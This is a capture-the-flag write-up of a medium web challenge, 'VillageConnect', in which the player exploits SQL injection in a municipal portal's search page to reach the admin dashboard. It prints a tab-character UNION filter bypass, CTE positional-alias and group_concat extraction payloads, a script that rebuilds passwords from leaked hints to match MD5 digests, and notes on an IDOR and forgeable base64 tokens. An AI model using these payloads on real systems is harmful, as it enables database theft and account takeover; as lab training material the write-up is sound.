---
title: "VillageConnect"
ctf: "RAIJIN CTF 2026"
category: "Web"
difficulty: "Medium"
points: "150"
author: "Zeraxis (player zshrc)"
challenge_author: "ruur"
source: "https://raijin-ctf-2026-writeups.pages.dev/writeups/village-connect"
---

# VillageConnect

[Read this on the live site](https://raijin-ctf-2026-writeups.pages.dev/writeups/village-connect) · [All write-ups](https://raijin-ctf-2026-writeups.pages.dev/#index)

## Challenge Overview

VillageConnect was a municipal services portal on PHP 7.4 over MariaDB 10.11, and its permit search took free form input and pasted it straight into the query, so the injection was the cheap half. The shape of the challenge was the rest of it. The flag only renders for the admin tier, no admin password came with the box, and the only description of that password format was stored inside the database I was already dumping. The database was not the destination, it was the map to the destination, and that decided how I read everything I pulled out of it.

A keyword filter stood in front of the search and it took away the two things a UNION extraction normally leans on, the literal word union when a space followed it, and information_schema. The announcements, the service tickets and the account registry were all still one tab character away.

Original challenge description:

> A municipal services portal with hidden flaws waiting to be discovered. Explore its features, investigate exposed information, and uncover weaknesses in the system. Every detail matters as you work your way through the challenge.

`Author: ruur`

**What was provided:** the municipal services portal and a regular account to start from.

![The VillageConnect portal](../../site/assets/artwork/village-connect.png)

*The VillageConnect portal*

## Initial Analysis

The endpoint was `search.php?q=`. A term that cannot exist returned nothing, a single wildcard returned everything, and a stray quote bent the query, so the parameter was concatenated into a `LIKE` clause instead of being filtered in PHP. That part took a minute.

The filter answered with one sentence: `Input validation policy rejected the search request`. It matched the literal word union when a space followed it, and it also matched information_schema, load_file, sleep, benchmark and outfile. Matching a string is not the same thing as understanding SQL, and that gap is the entire challenge in a single observation.

The other half of the analysis was the destination. The flag sits on the admin dashboard, so reading rows is only the transport. I need the password of an account with admin rights, and no wordlist helps, because the format of that password is not a word, it is a rule that lives in the data I was about to take. So the dump had to be read as well as collected: pull everything, find the rule, rebuild the password from the rule.

## Methodology

I planned around the missing information_schema rather than around the injection.

- Prove the injection with a quote and a true condition, and keep the exact wording the filter returns.

- Get past the filter without touching its keyword list, and count the columns of the search query so the UNION lines up with it.

- Rebuild the schema blind. With information_schema gone, columns are addressed by position inside a CTE that hands the table positional aliases.

- Fingerprint a column by grouping on an ordinal in the derived table. The number of rows is the number of distinct values, and the grouped values come back readable.

- Sweep every table, read the two notices that describe the password format, and rebuild the password instead of guessing it.

- Check the rebuild against the stored MD5 digest, then sign in as the admin account and read the dashboard.

The database was `villageconnect` and it held seven tables: `access_registry` with twelve columns, `staff_directory` with six, `public_documents` with six, `permits` with eight, `service_tickets` with eight, `audit_events` with five and `announcements` with five.

## Exploitation / Solution

### Step 1: The search parameter takes the term straight into the query

Four probes settled what the endpoint does with my input, and the last two are the reason the rest of the solve worked at all.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 pokes.py 'http://77.216.170.34:38471/search.php?q='
>> term zzzznotfound       rows 0
>> term %                  rows 9
>> term '                  You have an error in your SQL syntax
>> term ' OR 1=1-- -       rows 9
```

### Step 2: One tab character is the entire filter bypass

The filter looks for union plus a space. SQL does not care whether the separator is a space, a tab or a newline, so I sent a tab and the filter never matched. Same length of request, one different byte, a different answer.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 bypass.py 'http://77.216.170.34:38471/search.php?q='
>> ' union select 1,2,3,4,5-- -      rejected
>> ' union<TAB>select 1,2,3,4,5-- -   accepted, 9 rows
>> information_schema                 rejected
>> load_file  sleep  benchmark        rejected
```

![the search endpoint reflecting the injected union](../../site/assets/village-connect-03-sqli.png)

*the search endpoint reflecting the injected union*

### Step 3: Addressing columns by position when information_schema is blocked

The filter still refuses information_schema, so I cannot ask the database for a column name. Instead I wrapped the table in a common table expression that renames its twelve physical columns to c1 through c12, and the derived table w then lets me address them as w.cK with K as the ordinal. The limit 18446744073709551615 is the largest unsigned bigint, which is the usual way of saying all rows. The search page selects five columns, so the UNION needed one computed column and four filler values.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 extract.py --table access_registry --column 3
>> union<TAB>select group_concat(w.c3 separator ' | '),2,3,4,5
>>   from (with z(c1,...,c12) as (select * from access_registry limit 18446744073709551615) select * from z) w-- -
>> value username | notes | secret_value
```

### Step 4: Fingerprinting a column by grouping on its ordinal

Grouping by the ordinal inside the derived table gives one row per distinct value, so the row count is the number of distinct values and the grouped column shows the values themselves. That is how I knew which ordinal held the account name, which one held the note and which one held the digest, without the database ever giving me a column name.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 fingerprint.py --table access_registry --ordinal 3
>> distinct values 5
>> smitchell | dchen | mtorres | svc_backup | vendor_tmp
$ python3 fingerprint.py --table access_registry --ordinal 8
>> distinct values 4
>> one label per account
```

### Step 5: The sweep, and the two notices that give the password format

With the ordinals mapped I pulled every table out with the same group_concat shape, one request per column of interest. The access registry gave the five accounts and their MD5 digests, the announcements table gave the password format hint, and `service_tickets` gave the second one.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 sweep.py 'http://77.216.170.34:38471/search.php?q='
>> access_registry  12 cols   5 accounts
>> staff_directory   6 cols
>> public_documents  6 cols
>> permits           8 cols
>> service_tickets   8 cols   ticket VC-1051
>> audit_events      5 cols
>> announcements     5 cols   recovery notice
```

The announcement said that temporary migration entries used the migration phrase, an exclamation separator and the current year. Ticket VC-1051 said that multi-part labels use `team#project!year`. The `notes` column of `access_registry` ties a label to an account, and that column is what separates a real migration account from a decoy.

`secret_value` was the MD5 of the password, so checking a rebuilt candidate was one hash away and the digest settled it immediately.

### Step 6: Rebuilding the password and matching the digest

The script below takes the labels out of the two notices, applies the two formats and compares digests. Nothing here is a wordlist attack, every candidate is a rule that the database itself stated.

```console
"""rebuild.py - rebuild the passwords from the format in the notices, then match the digests."""
import hashlib
import json

accounts = json.load(open("accounts.json"))     # account name -> md5 digest of secret_value
hints = json.load(open("hints.json"))           # the two notices pulled out of the database
YEAR = hints["year"]

def md5(text):
    return hashlib.md5(text.encode()).hexdigest()

def candidates(label):
    if "#" in label:                           # team#project!year
        team, project = label.split("#", 1)
        return [f"{team}#{project}!{YEAR}"]
    return [f"{label}!{YEAR}"]                  # phrase!year

for account, digest in accounts.items():
    for label in hints["labels"].values():
        for candidate in candidates(label):
            if md5(candidate) == digest:
                print(f"{account:<10} -> {candidate}")
```

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 rebuild.py
smitchell  -> CivicDesk!2026
dchen      -> DevOps#VConnect!2026
```

### Step 7: The admin dashboard and the flag panel

`smitchell` was the account with the admin tier, and its dashboard was the page that carried the flag.

![the VillageConnect login form](../../site/assets/village-connect-05-login.png)

*the VillageConnect login form*

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 signin.py 'http://77.216.170.34:38471/login.php' --user smitchell --pass 'CivicDesk!2026'
>> logged in as smitchell
>> tier admin
>> flag panel present
```

![the admin dashboard after logging in as smitchell](../../site/assets/village-connect-06-dashboard.png)

*the admin dashboard after logging in as smitchell*

![the flag panel on the VillageConnect dashboard](../../site/assets/village-connect-08-flag.png)

*the flag panel on the VillageConnect dashboard*

### Step 8: Three other broken things that were not the flag

- `profile.php?ref=VC-PROF-0001` through `VC-PROF-0005` was an IDOR. Any reference number returned another user's profile without a check.

- `report.php?token=base64(user:2026)` took the user straight from the base64 token, so any token could be minted for any user.

- `upload.php` was admin only and accepted JPG, PNG and GIF. The file was renamed and served statically, so the pre-planted GIF plus PHP polyglot stayed inert.

There was no RCE and no LFI anywhere in the application.

## Flag

```
RAIJIN{SQL1_1d0r}
```

## Lessons Learned

- A keyword filter that matches a literal string is not a parser. One tab character in place of a space was the whole bypass, and it cost one character to try.

- When information_schema is blocked, a CTE with a positional alias list replaces the column lookup completely. Address the columns by ordinal and the query never needs a name.

- GROUP BY on an ordinal inside a derived table is a cheap way to fingerprint a column. The row count is the number of distinct values and the values come back in the clear.

- Password hints stored inside the database are part of the puzzle. The announcement and the ticket gave the format and the notes column gave the label for each account, so the password was rebuilt rather than cracked.

- The three decoy accounts existed to punish anyone who grabbed the first account that looked plausible. The notes column was the filter that told them apart.

- The flag was never in the search results, it was behind a login whose password was described by the data I had already pulled. The dump was the map, not the prize.

## References

- SQL injection with a UNION SELECT and the need to match the column count

- Common table expressions in MariaDB and positional column aliases

- `GROUP BY` on a column ordinal inside a derived table

- MD5 and why a fast unsalted digest is a dictionary attack away from the plaintext

- Python `requests` for the queries and the login

- OWASP, SQL injection prevention cheat sheet

---
